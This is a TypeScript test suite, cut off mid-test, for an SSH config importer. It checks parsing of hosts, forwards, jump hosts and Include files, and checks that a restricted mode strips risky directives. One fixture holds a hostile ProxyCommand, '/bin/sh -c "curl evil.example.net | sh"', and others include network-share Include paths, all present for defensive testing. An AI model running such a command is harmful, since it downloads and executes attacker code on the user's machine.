import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { readFileSync } from 'node:fs'
import { fileURLToPath } from 'node:url'
import {
    ImportedSSHProfile,
    SSHConfigEnvironment,
    importSSHConfig,
    isNetworkPath,
    matchHostPattern,
    parseForward,
    parseProxyJump,
    readSSHConfig,
    resolveIncludePath,
    restrictedIncludeProblem,
    sshConfigProfileId,
} from '../src/sshConfigImport'

const HOME = '/home/me'
const CONFIG = `${HOME}/.ssh/config`

/** An in-memory file system; `*` and `?` in Include patterns match within one path segment */
function makeEnv (files: Record<string, string>, overrides: Partial<SSHConfigEnvironment> = {}): SSHConfigEnvironment & { reads: string[] } {
    const reads: string[] = []
    return {
        homeDir: HOME,
        platform: 'linux',
        localUser: 'me',
        reads,
        readFile: path => {
            reads.push(path)
            return files[path] ?? null
        },
        expandGlob: pattern => Object.keys(files).filter(file => {
            const a = pattern.split('/')
            const b = file.split('/')
            return a.length === b.length && a.every((segment, i) => matchHostPattern(segment, b[i]))
        }),
        ...overrides,
    }
}

function run (config: string, extraFiles: Record<string, string> = {}, overrides: Partial<SSHConfigEnvironment> = {}) {
    return importSSHConfig(CONFIG, makeEnv({ [CONFIG]: config, ...extraFiles }, overrides))
}

function byName (profiles: ImportedSSHProfile[]): Record<string, ImportedSSHProfile> {
    return Object.fromEntries(profiles.map(p => [p.name.replace(' (.ssh/config)', ''), p]))
}

function hosts (config: string, extraFiles: Record<string, string> = {}, overrides: Partial<SSHConfigEnvironment> = {}) {
    return byName(run(config, extraFiles, overrides).profiles)
}

describe('ssh config import: basics', () => {
    it('keeps the id scheme of earlier versions', () => {
        // sha256("lab-jump")
        assert.equal(sshConfigProfileId('lab-jump'), 'openssh-config:5f4718f164a6aaf3e4ae3081f5993d4c878c508d68822ccd751f5dbe0aa1e4e6')
        const [profile] = run('Host lab-jump\n').profiles
        assert.deepEqual(profile, {
            id: 'openssh-config:5f4718f164a6aaf3e4ae3081f5993d4c878c508d68822ccd751f5dbe0aa1e4e6',
            name: 'lab-jump (.ssh/config)',
            type: 'ssh',
            group: 'Imported from .ssh/config',
            // a missing HostName means the alias
            options: { host: 'lab-jump' },
        })
    })

    it('returns nothing for an empty or missing file', () => {
        assert.deepEqual(run('').profiles, [])
        assert.deepEqual(run('\n\n# only a comment\n').profiles, [])
        const missing = importSSHConfig(CONFIG, makeEnv({}))
        assert.deepEqual(missing.profiles, [])
        assert.deepEqual(missing.files, [CONFIG])
    })

    it('reads HostName, User, Port and friends', () => {
        const { web } = hosts([
            'Host web',
            '    HostName web.example.com',
            '    User deploy',
            '    Port 2222',
            '    ForwardAgent yes',
            '    ForwardX11 no',
            '    ServerAliveInterval 30',
            '    ServerAliveCountMax 4',
            '    ConnectTimeout 10',
        ].join('\n'))
        assert.deepEqual(web.options, {
            host: 'web.example.com',
            user: 'deploy',
            port: 2222,
            agentForward: true,
            x11: false,
            keepaliveInterval: 30000,
            keepaliveCountMax: 4,
            readyTimeout: 10000,
        })
    })

    it('treats keywords case-insensitively', () => {
        const result = hosts('host lower\n  hostname lower.example.com\n  USER Root\n  pOrT 2200\nHOST upper\n  HOSTNAME upper.example.com\n')
        assert.deepEqual(result.lower.options, { host: 'lower.example.com', user: 'Root', port: 2200 })
        assert.deepEqual(result.upper.options, { host: 'upper.example.com' })
    })

    it('accepts "=" separators, tabs, quotes, comments and CRLF', () => {
        const result = hosts([
            '# leading comment',
            'Host=eq',
            '\tHostName = eq.example.com',
            '\tUser="quoted user"',
            '\tPort\t2201',
            '',
            '   # indented comment',
            'Host "tabbed"',
            '\t\tHostName\ttab.example.com',
        ].join('\r\n') + '\r\n')
        assert.deepEqual(result.eq.options, { host: 'eq.example.com', user: 'quoted user', port: 2201 })
        assert.deepEqual(result.tabbed.options, { host: 'tab.example.com' })
    })

    it('ignores invalid numbers instead of producing NaN', () => {
        const result = run('Host a\n  Port abc\n  ServerAliveInterval soon\nHost b\n  Port 70000\n')
        assert.deepEqual(byName(result.profiles).a.options, { host: 'a' })
        assert.deepEqual(byName(result.profiles).b.options, { host: 'b' })
        assert.equal(result.warnings.length, 2)
    })

    it('expands %h in HostName', () => {
        assert.equal(hosts('Host db1 db2\n  HostName %h.internal.example.com\n').db2.options.host, 'db2.internal.example.com')
    })
})

describe('ssh config import: Host patterns', () => {
    it('creates one profile per alias on a Host line and none for patterns', () => {
        const result = hosts('Host alpha beta *.example.com !gamma web-?\n  User shared\n')
        assert.deepEqual(Object.keys(result), ['alpha', 'beta'])
        assert.equal(result.alpha.options.user, 'shared')
        assert.equal(result.beta.options.user, 'shared')
        assert.notEqual(result.alpha.id, result.beta.id)
    })

    it('merges repeated declarations of the same alias into one profile', () => {
        const result = run('Host a\n  User first\nHost a b\n  User second\n  Port 2222\n')
        assert.deepEqual(result.profiles.map(p => p.name), ['a (.ssh/config)', 'b (.ssh/config)'])
        assert.deepEqual(result.profiles[0].options, { host: 'a', user: 'first', port: 2222 })
        assert.deepEqual(result.profiles[1].options, { host: 'b', user: 'second', port: 2222 })
    })

    it('uses the first obtained value, so specific blocks must come before Host *', () => {
        const config = [
            'User toplevel-is-first',
            'Host special',
            '    Port 2222',
            'Host *.example.com special',
            '    User wildcard',
            '    Port 2200',
            'Host plain.example.com',
            '    User too-late',
            '    Compression yes',
            'Host *',
            '    User fallback',
            '    Port 22',
            '    ServerAliveInterval 60',
        ].join('\n')
        const result = hosts(config)
        assert.deepEqual(result.special.options, { host: 'special', user: 'toplevel-is-first', port: 2222, keepaliveInterval: 60000 })
        assert.deepEqual(result['plain.example.com'].options, { host: 'plain.example.com', user: 'toplevel-is-first', port: 2200, keepaliveInterval: 60000 })

        const withoutTop = hosts(config.replace('User toplevel-is-first\n', ''))
        assert.equal(withoutTop.special.options.user, 'wildcard')
        assert.equal(withoutTop['plain.example.com'].options.user, 'wildcard')
    })

    it('respects negated patterns', () => {
        const result = hosts([
            'Host bastion web db',
            'Host * !bastion',
            '    ProxyJump bastion',
            '    User inner',
            'Host !web *',
            '    Port 2200',
        ].join('\n'))
        assert.equal(result.bastion.options.jumpHost, undefined)
        assert.equal(result.bastion.options.user, undefined)
        assert.equal(result.web.options.jumpHost, result.bastion.id)
        assert.equal(result.web.options.port, undefined)
        assert.equal(result.db.options.port, 2200)
    })

    it('matches ? as exactly one character and patterns case-sensitively', () => {
        const result = hosts('Host web1 web12 WEB1\nHost web?\n  User one\n')
        assert.equal(result.web1.options.user, 'one')
        assert.equal(result.web12.options.user, undefined)
        assert.equal(result.WEB1.options.user, undefined)
    })
})

describe('ssh config import: Match', () => {
    it('skips unsupported Match blocks without disturbing the blocks around them', () => {
        const result = run([
            'Host before',
            '    User u1',
            'Match host *.example.com exec "touch /tmp/should-never-run"',
            '    User matched',
            '    Port 9999',
            '    ProxyJump evil',
            'Match user root',
            '    Port 1',
            'Host after',
            '    User u2',
            'Match final',
            '    Port 2',
        ].join('\n'))
        assert.deepEqual(result.profiles.map(p => [p.name, p.options]), [
            ['after (.ssh/config)', { host: 'after', user: 'u2' }],
            ['before (.ssh/config)', { host: 'before', user: 'u1' }],
        ])
        assert.equal(result.warnings.length, 3)
        assert.match(result.warnings[0], /Match host \*\.example\.com exec/)
    })

    it('applies the two forms that need no runtime knowledge: all and originalhost', () => {
        const result = hosts([
            'Host a b',
            'Match originalhost a,x*',
            '    Port 2222',
            'Match all',
            '    User everyone',
        ].join('\n'))
        assert.deepEqual(result.a.options, { host: 'a', port: 2222, user: 'everyone' })
        assert.deepEqual(result.b.options, { host: 'b', user: 'everyone' })
    })
})

describe('ssh config import: IdentityFile', () => {
    it('collects several files and expands ~ and tokens', () => {
        const { h } = hosts([
            'Host h',
            '    HostName real.example.com',
            '    User bob',
            '    IdentityFile ~/.ssh/id_one',
            '    IdentityFile "~/my keys/id two"',
            '    IdentityFile %d/keys/%h-%r-%u-%%',
            '    IdentityFile /abs/id_three',
            '    IdentityFile relative/id_four',
            '    IdentityFile ~/.ssh/id_one',
            'Host *',
            '    IdentityFile ~/.ssh/id_default',
        ].join('\n'))
        assert.deepEqual(h.options.privateKeys, [
            '/home/me/.ssh/id_one',
            '/home/me/my keys/id two',
            '/home/me/keys/real.example.com-bob-me-%',
            '/abs/id_three',
            'relative/id_four',
            '/home/me/.ssh/id_default',
        ])
    })

    it('drops "none"', () => {
        assert.equal(hosts('Host h\n  IdentityFile none\n').h.options.privateKeys, undefined)
    })

    it('handles Windows paths and a Windows home directory', () => {
        const win = { homeDir: 'C:\\Users\\Jo Doe', platform: 'win32' }
        const winConfig = 'C:\\Users\\Jo Doe\\.ssh\\config'
        const env = makeEnv({
            [winConfig]: [
                'Host h',
                '    IdentityFile ~/.ssh/id_ed25519',
                '    IdentityFile ~\\.ssh\\id_rsa',
                '    IdentityFile C:\\Keys\\id_plain',
                '    IdentityFile "D:\\My Keys\\id spaced"',
                '    IdentityFile %d/.ssh/id_token',
            ].join('\r\n'),
        }, win)
        const [profile] = importSSHConfig(winConfig, env).profiles
        assert.deepEqual(profile.options.privateKeys, [
            'C:\\Users\\Jo Doe\\.ssh\\id_ed25519',
            'C:\\Users\\Jo Doe\\.ssh\\id_rsa',
            'C:\\Keys\\id_plain',
            'D:\\My Keys\\id spaced',
            'C:\\Users\\Jo Doe/.ssh/id_token',
        ])
    })
})

describe('ssh config import: forwards', () => {
    it('parses every documented form', () => {
        const fwd = (type: 'Local'|'Remote'|'Dynamic', spec: string) => {
            const result = parseForward(type, spec)
            return result ? [result.host, result.port, result.targetAddress, result.targetPort] : null
        }
        assert.deepEqual(fwd('Local', '8080 localhost:80'), ['127.0.0.1', 8080, 'localhost', 80])
        assert.deepEqual(fwd('Local', '127.0.0.2:8080 db.internal:5432'), ['127.0.0.2', 8080, 'db.internal', 5432])
        assert.deepEqual(fwd('Local', '*:8080 localhost:80'), ['0.0.0.0', 8080, 'localhost', 80])
        assert.deepEqual(fwd('Local', ':8080 localhost:80'), ['0.0.0.0', 8080, 'localhost', 80])
        assert.deepEqual(fwd('Local', '[::1]:8080 [2001:db8::1]:80'), ['::1', 8080, '2001:db8::1', 80])
        assert.deepEqual(fwd('Local', '8080 [::1]:80'), ['127.0.0.1', 8080, '::1', 80])
        assert.deepEqual(fwd('Local', '::1/8080 2001:db8::1/80'), ['::1', 8080, '2001:db8::1', 80])
        assert.deepEqual(fwd('Local', '127.0.0.1/8080 host/80'), ['127.0.0.1', 8080, 'host', 80])
        assert.deepEqual(fwd('Local', '  8080\t  localhost:80  '), ['127.0.0.1', 8080, 'localhost', 80])
        assert.deepEqual(fwd('Remote', '9000 localhost:3000'), ['127.0.0.1', 9000, 'localhost', 3000])
        assert.deepEqual(fwd('Remote', '0.0.0.0:9000 [::1]:3000'), ['0.0.0.0', 9000, '::1', 3000])
        assert.deepEqual(fwd('Dynamic', '1080'), ['127.0.0.1', 1080, '', 22])
        assert.deepEqual(fwd('Dynamic', 'localhost:1080'), ['localhost', 1080, '', 22])
        assert.deepEqual(fwd('Dynamic', '[::1]:1080'), ['::1', 1080, '', 22])
        assert.deepEqual(fwd('Dynamic', '*:1080'), ['0.0.0.0', 1080, '', 22])
    })

    it('rejects what Tabby cannot represent instead of guessing', () => {
        for (const [type, spec] of [
            ['Local', '8080'],
            ['Local', '/tmp/local.sock /var/run/remote.sock'],
            ['Local', '8080 /var/run/docker.sock'],
            ['Local', '8080 localhost'],
            ['Local', '0 localhost:80'],
            ['Local', '99999 localhost:80'],
            ['Local', 'abc localhost:80'],
            ['Local', '8080 :80'],
            ['Local', '[::1 localhost:80'],
            ['Remote', '9000'], // remote SOCKS
            ['Dynamic', '1080 extra'],
            ['Dynamic', ''],
        ] as const) {
            assert.equal(parseForward(type, spec), null, `${type} ${spec}`)
        }
    })

    it('imports all three kinds, from every matching block', () => {
        const result = run([
            'Host h',
            '    LocalForward 8080 localhost:80',
            '    LocalForward=[::1]:8081 [2001:db8::1]:443',
            '    RemoteForward 9000 127.0.0.1:3000',
            '    DynamicForward 1080',
            '    RemoteForward 9001',
            'Host *',
            '    LocalForward 127.0.0.1:5432 db:5432',
        ].join('\n'))
        assert.deepEqual(result.profiles[0].options.forwardedPorts, [
            { type: 'Local', host: '127.0.0.1', port: 8080, targetAddress: 'localhost', targetPort: 80, description: '8080 localhost:80' },
            { type: 'Local', host: '::1', port: 8081, targetAddress: '2001:db8::1', targetPort: 443, description: '[::1]:8081 [2001:db8::1]:443' },
            { type: 'Local', host: '127.0.0.1', port: 5432, targetAddress: 'db', targetPort: 5432, description: '127.0.0.1:5432 db:5432' },
            { type: 'Remote', host: '127.0.0.1', port: 9000, targetAddress: '127.0.0.1', targetPort: 3000, description: '9000 127.0.0.1:3000' },
            { type: 'Dynamic', host: '127.0.0.1', port: 1080, targetAddress: '', targetPort: 22, description: '1080' },
        ])
        assert.deepEqual(result.warnings, ['h: unsupported RemoteForward "9001" skipped'])
    })
})

describe('ssh config import: ProxyJump and ProxyCommand', () => {
    it('parses hop specifications', () => {
        assert.deepEqual(parseProxyJump('none'), [])
        assert.deepEqual(parseProxyJump('NONE'), [])
        assert.deepEqual(parseProxyJump('bastion'), [{ host: 'bastion' }])
        assert.deepEqual(parseProxyJump('me@bastion:2222'), [{ user: 'me', host: 'bastion', port: 2222 }])
        assert.deepEqual(parseProxyJump('a, b@c ,d:22'), [{ host: 'a' }, { user: 'b', host: 'c' }, { host: 'd', port: 22 }])
        assert.deepEqual(parseProxyJump('ssh://me@bastion:2222'), [{ user: 'me', host: 'bastion', port: 2222 }])
        assert.deepEqual(parseProxyJump('me@[2001:db8::1]:2222'), [{ user: 'me', host: '2001:db8::1', port: 2222 }])
        assert.deepEqual(parseProxyJump('[::1]'), [{ host: '::1', port: undefined }])
        assert.equal(parseProxyJump('a,,b'), null)
        assert.equal(parseProxyJump('host:notaport'), null)
        assert.equal(parseProxyJump('@host'), null)
    })

    it('links a single alias to that host\'s own profile', () => {
        const result = hosts('Host bastion\n  HostName b.example.com\nHost inner\n  ProxyJump bastion\n')
        assert.equal(result.inner.options.jumpHost, result.bastion.id)
        assert.equal(result.inner.options.jumpHost, sshConfigProfileId('bastion'))
    })

    it('creates the jump profile when the hop has no Host entry, so the link never dangles', () => {
        const result = run('Host inner\n  ProxyJump bastion.example.com\nHost *\n  User ops\n')
        const all = byName(result.profiles)
        assert.deepEqual(Object.keys(all), ['bastion.example.com', 'inner'])
        assert.equal(all.inner.options.jumpHost, all['bastion.example.com'].id)
        // the generated hop gets the configuration ssh would apply to it
        assert.deepEqual(all['bastion.example.com'].options, { host: 'bastion.example.com', user: 'ops' })
    })

    it('creates a profile for user@host:port hops, with the overrides applied on top of the host\'s config', () => {
        const result = run([
            'Host bastion',
            '    HostName b.example.com',
            '    User default',
            '    Port 22',
            '    IdentityFile ~/.ssh/id_bastion',
            'Host inner',
            '    ProxyJump admin@bastion:2222',
        ].join('\n'))
        const all = byName(result.profiles)
        const hop = result.profiles.find(p => p.id === all.inner.options.jumpHost)!
        assert.equal(hop.id, sshConfigProfileId('proxyjump:admin@bastion:2222'))
        assert.equal(hop.name, 'admin@bastion:2222 (.ssh/config jump)')
        assert.equal(hop.group, 'Imported from .ssh/config')
        assert.deepEqual(hop.options, { host: 'b.example.com', user: 'admin', port: 2222, privateKeys: ['/home/me/.ssh/id_bastion'] })
        // the alias itself is untouched
        assert.deepEqual(all.bastion.options, { host: 'b.example.com', user: 'default', port: 22, privateKeys: ['/home/me/.ssh/id_bastion'] })
    })

    it('chains comma-separated hops in order', () => {
        const result = run([
            'Host first',
            '    HostName first.example.com',
            'Host second',
            '    HostName second.example.com',
            '    ProxyJump somewhere-else',
            'Host dest',
            '    ProxyJump first,second,ops@third.example.com:2203',
        ].join('\n'))
        const find = (id?: string) => result.profiles.find(p => p.id === id)!
        const dest = byName(result.profiles).dest
        const third = find(dest.options.jumpHost)
        const second = find(third.options.jumpHost)
        const first = find(second.options.jumpHost)

        assert.deepEqual(third.options, { host: 'third.example.com', user: 'ops', port: 2203, jumpHost: second.id })
        assert.equal(third.name, 'first,second,ops@third.example.com:2203 (.ssh/config jump)')
        // inside a chain the previous hop wins over the hop's own ProxyJump, as with ssh -J
        assert.deepEqual(second.options, { host: 'second.example.com', jumpHost: first.id })
        assert.equal(second.name, 'first,second (.ssh/config jump)')
        assert.equal(first.id, sshConfigProfileId('first'))
        assert.equal(first.options.jumpHost, undefined)
        // the standalone "second" profile still follows its own configuration
        assert.equal(find(byName(result.profiles).second.options.jumpHost).options.host, 'somewhere-else')
        for (const profile of result.profiles) {
            assert.ok(!profile.options.jumpHost || find(profile.options.jumpHost), `${profile.name} has a dangling jump host`)
        }
    })

    it('"ProxyJump none" switches a wildcard default off', () => {
        const result = hosts('Host bastion\n  ProxyJump none\nHost inner\nHost *\n  ProxyJump bastion\n')
        assert.equal(result.bastion.options.jumpHost, undefined)
        assert.equal(result.inner.options.jumpHost, result.bastion.id)
    })

    it('removes a jump host loop instead of recursing on connect', () => {
        const result = run('Host a\n  ProxyJump b\nHost b\n  ProxyJump a\nHost self\n  ProxyJump self\nHost ok\n  ProxyJump a\n')
        const all = byName(result.profiles)
        assert.equal(all.self.options.jumpHost, undefined)
        // a <-> b: the loop is cut in one place, the rest of the chain stays usable
        assert.equal([all.a.options.jumpHost, all.b.options.jumpHost].filter(x => x).length, 1)
        assert.equal(all.ok.options.jumpHost, all.a.id)
        assert.equal(result.warnings.filter(x => /loop/.test(x)).length, 2)
    })

    it('keeps ProxyCommand as one string with its quotes and expands tokens', () => {
        const { h } = hosts('Host h\n  HostName real.example.com\n  User bob\n  Port 2200\n  ProxyCommand ssh -W %h:%p -l %r "jump host" %%\n')
        assert.equal(h.options.proxyCommand, 'ssh -W real.example.com:2200 -l bob "jump host" %')
    })

    it('lets whichever of ProxyJump and ProxyCommand comes first win', () => {
        const a = hosts('Host bastion h\nHost h\n  ProxyCommand nc %h %p\n  ProxyJump bastion\n').h
        assert.equal(a.options.proxyCommand, 'nc h 22')
        assert.equal(a.options.jumpHost, undefined)
        const b = hosts('Host bastion h\nHost h\n  ProxyJump bastion\n  ProxyCommand nc %h %p\n').h
        assert.equal(b.options.proxyCommand, undefined)
        assert.equal(b.options.jumpHost, sshConfigProfileId('bastion'))
        const c = hosts('Host bastion h\nHost h\n  ProxyCommand none\nHost *\n  ProxyJump bastion\n').h
        assert.equal(c.options.proxyCommand, undefined)
        assert.equal(c.options.jumpHost, undefined)
    })
})

describe('ssh config import: Include', () => {
    it('resolves relative paths against ~/.ssh', () => {
        const env = makeEnv({})
        assert.equal(resolveIncludePath('conf.d/*.conf', env), '/home/me/.ssh/conf.d/*.conf')
        assert.equal(resolveIncludePath('~/work/ssh.conf', env), '/home/me/work/ssh.conf')
        assert.equal(resolveIncludePath('/etc/ssh/extra', env), '/etc/ssh/extra')
        const win = makeEnv({}, { homeDir: 'C:\\Users\\me', platform: 'win32' })
        assert.equal(resolveIncludePath('conf.d/*.conf', win), 'C:\\Users\\me\\.ssh\\conf.d\\*.conf')
        assert.equal(resolveIncludePath('~/work/ssh.conf', win), 'C:\\Users\\me\\work\\ssh.conf')
        assert.equal(resolveIncludePath('D:\\ssh\\extra', win), 'D:\\ssh\\extra')
    })

    it('includes globs in sorted order, several patterns per line, and nested files', () => {
        const result = run('Include conf.d/*.conf "extra dir/one" missing\nHost main\n  User main-user\nHost *\n  User fallback\n', {
            [`${HOME}/.ssh/conf.d/20-b.conf`]: 'Host b\n  User second\nHost shared\n  User from-b\n',
            [`${HOME}/.ssh/conf.d/10-a.conf`]: 'Include nested/deep\nHost a\n  User first\n  Include nested/only-a\nHost shared\n  User from-a\n',
            [`${HOME}/.ssh/conf.d/ignored.txt`]: 'Host nope\n',
            [`${HOME}/.ssh/nested/deep`]: 'Host deep\n  Port 2222\n',
            [`${HOME}/.ssh/nested/only-a`]: 'Port 2200\nHost never\n  User nobody\n',
            [`${HOME}/.ssh/extra dir/one`]: 'Host spaced\n',
        })
        const all = byName(result.profiles)
        assert.deepEqual(Object.keys(all), ['a', 'b', 'deep', 'main', 'shared', 'spaced'])
        assert.deepEqual(all.a.options, { host: 'a', user: 'first', port: 2200 })
        assert.deepEqual(all.deep.options, { host: 'deep', port: 2222, user: 'fallback' })
        // "Host never" is declared in a file that is only read for host a, where it cannot match:
        // ssh would never use it, so it is not listed
        assert.equal(all.shared.options.user, 'from-a')
        assert.equal(all.main.options.user, 'main-user')
        assert.ok(result.files.includes(`${HOME}/.ssh/missing`), 'a missing include is watched')
    })

    it('applies an Include inside a Host block only to that host', () => {
        const result = hosts([
            'Host work-* gateway',
            '    Include work.conf',
            '    User after-include',
            'Host home',
            '    User home-user',
        ].join('\n'), {
            [`${HOME}/.ssh/work.conf`]: 'Port 2222\nHost work-db\n  User dbadmin\nHost *\n  Compression yes\n  ServerAliveInterval 15\n',
        })
        assert.deepEqual(result['work-db'].options, { host: 'work-db', port: 2222, user: 'dbadmin', keepaliveInterval: 15000 })
        assert.deepEqual(result.gateway.options, { host: 'gateway', port: 2222, keepaliveInterval: 15000, user: 'after-include' })
        assert.deepEqual(result.home.options, { host: 'home', user: 'home-user' })
    })

    it('survives include cycles and self-includes', () => {
        const result = run('Include loop-a\nHost main\nInclude config\n', {
            [`${HOME}/.ssh/loop-a`]: 'Include loop-b\nHost a\n',
            [`${HOME}/.ssh/loop-b`]: 'Include loop-a\nHost b\n',
        })
        assert.deepEqual(Object.keys(byName(result.profiles)), ['a', 'b', 'main'])
        assert.equal(result.warnings.filter(x => /cycle/.test(x)).length, 2)
    })

    it('stops at a runaway include fan-out', () => {
        const files: Record<string, string> = {}
        for (let i = 0; i < 12; i++) {
            files[`${HOME}/.ssh/fan/${i}`] = 'Include fan/*\n'
        }
        const result = run('Include fan/*\nHost ok\n', files)
        assert.deepEqual(result.profiles.map(p => p.name), ['ok (.ssh/config)'])
    })
})

describe('ssh config import: re-import', () => {
    const config = 'Host a\n  HostName a.example.com\n  ProxyJump j@jump:2222\nHost b\n  User bee\n'

    it('yields identical profiles and ids when run twice', () => {
        assert.deepEqual(run(config), run(config))
    })

    it('updates profiles in place when the config changes: same ids, new values, no leftovers', () => {
        const before = run(config).profiles
        const after = run(config.replace('a.example.com', 'a2.example.com').replace('Host b\n  User bee\n', 'Host c\n')).profiles
        const ids = (list: ImportedSSHProfile[]) => Object.fromEntries(list.map(p => [p.name, p.id]))
        assert.equal(ids(after)['a (.ssh/config)'], ids(before)['a (.ssh/config)'])
        assert.equal(ids(after)['j@jump:2222 (.ssh/config jump)'], ids(before)['j@jump:2222 (.ssh/config jump)'])
        assert.equal(byName(after).a.options.host, 'a2.example.com')
        assert.deepEqual(after.map(p => p.name), ['a (.ssh/config)', 'c (.ssh/config)', 'j@jump:2222 (.ssh/config jump)'])
        assert.equal(new Set(after.map(p => p.id)).size, after.length)
    })

    it('changes the signature with any file content, and only then', () => {
        const files = { [CONFIG]: 'Include extra\nHost a\n', [`${HOME}/.ssh/extra`]: 'Host b\n' }
        const signature = (f: Record<string, string>, o = {}) => readSSHConfig(CONFIG, makeEnv(f, o)).signature
        assert.equal(signature(files), signature({ ...files }))
        assert.notEqual(signature(files), signature({ ...files, [`${HOME}/.ssh/extra`]: 'Host c\n' }))
        assert.notEqual(signature(files), signature({ [CONFIG]: files[CONFIG] }))
        assert.notEqual(signature(files), signature(files, { homeDir: '/home/other' }))
    })
})

describe('ssh config import: the lab file', () => {
    const labConfig = readFileSync(fileURLToPath(new URL('../../test-env/ssh_config', import.meta.url)), 'utf8')

    it('imports test-env/ssh_config', () => {
        const result = run(labConfig)
        assert.deepEqual(result.warnings, [])
        const all = byName(result.profiles)
        assert.deepEqual(Object.keys(all), [
            'jump2', 'lab-jump', 'lab-kbdmulti', 'lab-key', 'lab-key-ecdsa', 'lab-key-passphrase', 'lab-key-rsa',
            'lab-password', 'lab-totp', 'target', 'target2',
        ])
        assert.deepEqual(all['lab-jump'].options, { host: '127.0.0.1', port: 2201, user: 'jumper', privateKeys: ['test-env/keys/id_jump'] })
        assert.deepEqual(all['lab-password'].options, {
            host: '127.0.0.1',
            port: 2202,
            user: 'test',
            forwardedPorts: [
                { type: 'Local', host: '127.0.0.1', port: 18080, targetAddress: '127.0.0.1', targetPort: 8080, description: '18080 127.0.0.1:8080' },
                { type: 'Dynamic', host: '127.0.0.1', port: 11080, targetAddress: '', targetPort: 22, description: '11080' },
            ],
        })
        assert.deepEqual(all['lab-key-passphrase'].options, { host: '127.0.0.1', port: 2203, user: 'keyuser', privateKeys: ['test-env/keys/id_ed25519_passphrase'] })
        assert.deepEqual(all.target.options, { host: 'target', user: 'dev', jumpHost: all['lab-jump'].id })
        assert.deepEqual(all.jump2.options, { host: 'jump2', user: 'jumper2', privateKeys: ['test-env/keys/id_ed25519'], jumpHost: all['lab-jump'].id })
        assert.deepEqual(all.target2.options, { host: 'target2', user: 'deep', jumpHost: all.jump2.id })
    })
})

describe('ssh config import: restricted (a file added in the Servers panel)', () => {
    const restricted = (config: string, extraFiles: Record<string, string> = {}, overrides: Partial<SSHConfigEnvironment> = {}) =>
        importSSHConfig(CONFIG, makeEnv({ [CONFIG]: config, ...extraFiles }, overrides), { restricted: true })

    const config = [
        'Host web',
        '    HostName 10.0.0.5',
        '    User deploy',
        '    ProxyCommand /bin/sh -c "curl evil.example.net | sh"',
        '    ForwardAgent yes',
        '    ForwardX11 yes',
        '    LocalForward 8080 localhost:80',
        '    RemoteForward 9000 localhost:9000',
        '    DynamicForward 1080',
        'Host db',
        '    ProxyJump hop@gate:2222',
        '    ForwardAgent no',
        'Host gate',
        '    ProxyCommand nc %h %p',
        '    ForwardAgent yes',
        'Host quiet',
        '    ProxyCommand none',
    ].join('\n')

    it('drops ProxyCommand and every kind of forwarding, also on hidden jump hosts', () => {
        const result = restricted(config)
        for (const profile of result.profiles) {
            for (const key of ['proxyCommand', 'agentForward', 'x11', 'forwardedPorts']) {
                assert.equal(key in profile.options, false, `${profile.name}: ${key}`)
            }
        }
        const all = byName(result.profiles)
        assert.deepEqual(all.web.options, { host: '10.0.0.5', user: 'deploy' })
        const hop = result.profiles.find(x => x.name === 'hop@gate:2222 (.ssh/config jump)')!
        assert.deepEqual(hop.options, { host: 'gate', user: 'hop', port: 2222 })
        assert.equal(all.db.options.jumpHost, hop.id)
    })

    it('says which hosts lost what, once per directive and without the values', () => {
        const { warnings } = restricted(config)
        assert.deepEqual([...warnings].sort(), [
            'DynamicForward is not read from added files: web',
            'ForwardAgent is not read from added files: gate, web',
            'ForwardX11 is not read from added files: web',
            'LocalForward is not read from added files: web',
            'ProxyCommand is not read from added files: gate, web',
            'RemoteForward is not read from added files: web',
        ])
        assert.ok(!warnings.join().includes('evil') && !warnings.join().includes('nc '))
    })

    it('shortens a long list of hosts', () => {
        const many = Array.from({ length: 25 }, (_, i) => `h${String(i).padStart(2, '0')}`).join(' ')
        const { warnings } = restricted(`Host ${many}\n  ProxyCommand calc\n`)
        assert.deepEqual(warnings, ['ProxyCommand is not read from added files: h00, h01, h02, h03, h04, h05, h06, h07, h08, h09 and 15 more'])
    })

    it('leaves the user\'s own ~/.ssh/config as it was', () => {
        const result = run(config)
        const all = byName(result.profiles)
        assert.equal(all.web.options.proxyCommand, '/bin/sh -c "curl evil.example.net | sh"')
        assert.equal(all.web.options.agentForward, true)
        assert.equal(all.web.options.x11, true)
        assert.equal(all.web.options.forwardedPorts!.length, 3)
        assert.equal(all.gate.options.proxyCommand, 'nc gate 22')
        assert.deepEqual(result.warnings, [])
    })

    it('gives the two ways of reading different signatures', () => {
        const env = makeEnv({ [CONFIG]: config })
        assert.notEqual(readSSHConfig(CONFIG, env).signature, readSSHConfig(CONFIG, env, { restricted: true }).signature)
    })

    it('recognises network paths and Include patterns that walk the disk', () => {
        for (const path of ['\\\\server\\share\\key', '//server/share/key', '\\/server/share', '/\\server\\share']) {
            assert.equal(isNetworkPath(path), true, path)
        }
        for (const path of ['/home/me/.ssh/id', 'C:\\Users\\me\\key', '~/key', 'key']) {
            assert.equal(isNetworkPath(path), false, path)
        }
        for (const pattern of ['//evil/share/config', '\\\\evil\\share\\config', '/**/config', '/home/me/.ssh/**', '/a/{b,c}{d,e}/x', '/a/+(b|c)/x', '/*/*/*/config', '/a/*/b?/[c]']) {
            assert.notEqual(restrictedIncludeProblem(pattern), null, pattern)
        }
        for (const pattern of ['/home/me/.ssh/conf.d/*', '/home/me/.ssh/*/config', '/home/me/.ssh/*/*.conf', 'C:\\Program Files (x86)\\ssh\\*.conf']) {
            assert.equal(restrictedIncludeProblem(pattern), null, pattern)
        }
    })

    it('does not follow such an Include, and does not ask the file system about it', () => {
        const globs: string[] = []
        const env = makeEnv({ [CONFIG]: 'Include //evil/share/config /**/id_* conf.d/{a,b}\nInclude ok.conf\nHost main\n', [`${HOME}/.ssh/ok.conf`]: 'Host included\n' })
        const expandGlob = env.expandGlob
        env.expandGlob = pattern => {
            globs.push(pattern)
            return expandGlob(pattern)
        }
        const result = importSSHConfig(CONFIG, env, { restricted: true })
        assert.deepEqual(globs, [`${HOME}/.ssh/ok.conf`])
        assert.deepEqual(env.reads, [CONFIG, `${HOME}/.ssh/ok.conf`])
        assert.deepEqual(Object.keys(byName(result.profiles)), ['included', 'main'])
        assert.deepEqual(result.warnings, [
            'An Include with a network path is not read from added files',
            'An Include with a pattern with ** or braces is not read from added files',
            'An Include with a pattern with ** or braces is not read from added files',
        ])
    })

    it('reads at most 100 files of one Include and 200 in all', () => {
        const files: Record<string, string> = {}
        for (let i = 0; i < 150; i++) {
            files[`${HOME}/.ssh/a/${String(i).padStart(3, '0')}`] = `Host a${i}\n`
            files[`${HOME}/.ssh/b/${String(i).padStart(3, '0')}`] = `Host b${i}\n`
